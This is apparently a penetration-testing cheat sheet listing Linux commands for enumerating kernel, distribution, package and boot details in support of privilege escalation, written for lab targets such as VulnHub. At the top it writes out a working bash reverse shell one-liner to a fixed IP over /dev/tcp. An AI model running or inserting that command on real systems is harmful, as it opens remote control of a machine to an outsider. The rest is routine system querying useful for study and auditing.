# Linux System & Kernel Enumeration Commands

These commands help gather core operating system and kernel details crucial for environment profiling, privilege escalation, or vulnerability assessment.

## Reverse Shell Example

```bash
bash -c 'exec bash -i &>/dev/tcp/192.168.1.7/443 <&1'
```


## General System Information

- Shows all available system, kernel, and machine information.

```bash
uname -a
```

```bash
Linux my_privilege 3.10.0-1062.18.1.el7.x86_64 #1 SMP Tue Mar 17 23:49:17 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux  
  
Linux  
  
my_privilege				- 	hostname  
  
3.10.0-1062.18.1.el7		-	Kernel Release  
  
x86_64						-	Machine Architecture

```

- Outputs only the kernel release version.

```bash
uname -r
```

- Detailed kernel, version, GCC, and compilation info.

```bash
cat /proc/version
```


## Linux Distribution Details

- Main OS info (ID, version, codename, etc.).

```bash
cat /etc/os-release
```

- CentOS/RHEL release info specifically.

```bash
cat /etc/redhat-release
```

- LSB (Linux Standard Base) release meta information.

```bash
cat /etc/lsb-release
```

- Aggregated release information for most distributions.

```bash
cat /etc/*-release
```

- Shows a distribution info summary.

```bash
lsb_release -a
```


## Advanced System Details

- Kernel and hardware summary, including virtualization.

```bash
hostnamectl
```

- Uptime and system load averages.

```bash
uptime
```

- Displays dmesg output filtered for Linux kernel initialization.

```bash
dmesg | grep -i linux
```

- Shows kernel or boot log lines (if systemd present).

```bash
journalctl | grep -i kernel
```

- List all current kernel parameters.

```bash
sysctl -a
```


## Installed Kernel Packages

- Shows the actively installed kernel version (RPM-based).

```bash
rpm -q kernel
```

- Lists all installed kernel-related packages (RPM-based).

```bash
rpm -qa | grep kernel
```

- Lists all kernel packages on Debian-based systems.

```bash
dpkg -l | grep kernel
```


## Kernel Images \& Boot Files

- Lists all available kernel images within the boot partition.

```bash
ls /boot | grep vmlinuz-
```

These commands collectively enumerate a Linux system’s OS, kernel, package details, distribution, and boot environment, supporting privilege escalation assessments, vulnerability research, and system auditing.

### References

- [VulnHub: Escalate My Privileges 1](https://www.vulnhub.com/entry/escalate-my-privileges-1,448/)
- [GTFOBins – Kernel Enumeration](https://gtfobins.github.io/)

## Related
- [Kernel Exploitation Using Dirty COW Vulnerability](Kernel-Exploitation-Using-Dirty-COW-Vulnerability.md) — exploit vulnerable kernel
- [Linux Privilege Escalation Enumeration and Analysis Tools](Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md) — automate enumeration
- [Linux User Details](Linux-User-Details.md) — enumerate users and logins
- [Network Interfaces and Configuration Enumeration](Network-Interfaces-and-Configuration-Enumeration.md) — enumerate networking
- [Linux Privilege Escalation](README.md) — parent privesc overview
